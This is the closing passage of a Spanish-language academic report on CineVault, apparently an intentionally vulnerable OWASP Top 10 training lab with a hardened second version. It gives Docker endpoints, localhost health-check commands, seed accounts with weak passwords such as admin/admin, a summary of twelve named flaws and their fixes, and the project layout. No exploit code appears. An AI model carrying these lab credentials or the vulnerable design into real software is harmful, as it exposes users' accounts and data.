| v1 (vulnerable) | http://localhost:3000 |
| v2 (segura, HTTPS) | https://localhost:8443 (o http://localhost:8080 → redirige) |
| v2 directa | http://localhost:3001 |

**Usuarios seed:** `admin@cinevault.com`/`admin` · `usuario1@cinevault.com` · `usuario2@cinevault.com`/`password` · `test@cinevault.com`/`test`.

**Verificación:**
```bash
curl http://localhost:3000/health          # v1 → 200
curl -k https://localhost:8443/health      # v2 HTTPS → 200
curl http://localhost:3001/health          # v2 directa → 200
openssl s_client -connect localhost:8443   # certificado CN=localhost
```

**Detener / re-seed:**
```bash
docker compose down        # detener (conserva datos)
docker compose down -v     # detener y borrar volúmenes (re-seed al arrancar)
```

**Sin Docker (alternativa):** `mysql:8` en contenedor + `cd cinevault/v1-vulnerable && npm install && npm start`.

---

## 13. Conclusión

CineVault demuestra de forma práctica el ciclo completo de una evaluación de seguridad: **explotación** de una versión intencionalmente vulnerable (OWASP Top 10) → **documentación y evidencia** → **remediación** en una versión segura → **verificación** de que los ataques fallan.

- La **v1** contiene y confirma 12 vulnerabilidades reales (SQLi con robo de credenciales, XSS, IDOR, RCE, SSRF, JWT forjable, etc.).
- La **v2** neutraliza las 12 mediante buenas prácticas: prepared statements, bcrypt, Helmet, rate-limit, `execFile`, validación anti-SSRF, RBAC y cookies seguras, desplegada detrás de **Nginx con HTTPS** (TLS 1.2/1.3, HSTS, CSP).
- Todo queda respaldado con **pruebas funcionales automatizadas** (7 suites por versión), **guías de pentest** y **evidencias reales** de cada ataque.

---

## 14. Referencias y estructura del proyecto

```
.
├── README.md                          # Índice y guía rápida
├── docker-compose.yml                 # Orquestación v1 + v2 + Nginx
├── Informe-general.md                 # ← este documento (docs/)
├── docs/
│   ├── arquitectura-despliegue.md     # Topología, tecnologías, flujo
│   └── guia-laboratorio-docker.md     # Cómo levantar el laboratorio
├── nginx/
│   ├── nginx.conf                     # Reverse proxy HTTPS, HSTS, CSP
│   └── certs/                         # Certificado SSL/TLS autofirmado (OpenSSL)
├── database/
│   ├── cinevault_v1.sql               # BD vulnerable (MD5)
│   └── cinevault_v2.sql               # BD segura (bcrypt + logs_seguridad)
└── cinevault/
    ├── v1-vulnerable/                 # Código vulnerable
    │   ├── server.js / tmdb.service.js / Dockerfile
    │   ├── docs/Documentacion-vulnerabilidades.md (+ .docx)
    │   ├── tests/                     # 7 suites funcionales
    │   └── views/                     # EJS (XSS en movie-detail.ejs)
    ├── v2-secure/                     # Código seguro
    │   ├── server.js / tmdb.service.js / Dockerfile
    │   ├── docs/Documentacion-mitigaciones.md (+ .docx)
    │   ├── tests/                     # 7 suites de verificación
    │   └── views/                     # EJS con escape <%= %>
    └── tests/
        ├── guia-penetracion-v1.md (+ .docx)
        ├── guia-penetracion-v2.md (+ .docx)
        ├── pentest-v1/                # Scripts y evidencias v1
        └── pentest-v2/                # Scripts y evidencias v2
```

**Documentos clave:**
- Vulnerabilidades v1: `cinevault/v1-vulnerable/docs/Documentacion-vulnerabilidades.md`
- Mitigaciones v2: `cinevault/v2-secure/docs/Documentacion-mitigaciones.md`
- Guía pentest v1: `cinevault/tests/guia-penetracion-v1.md`
- Guía verificación v2: `cinevault/tests/guia-penetracion-v2.md`
- Arquitectura: `docs/arquitectura-despliegue.md` · Guía Docker: `docs/guia-laboratorio-docker.md`

**Créditos:** contenido cinematográfico TMDB API · Proyecto académico de ciberseguridad basado en OWASP Top 10.
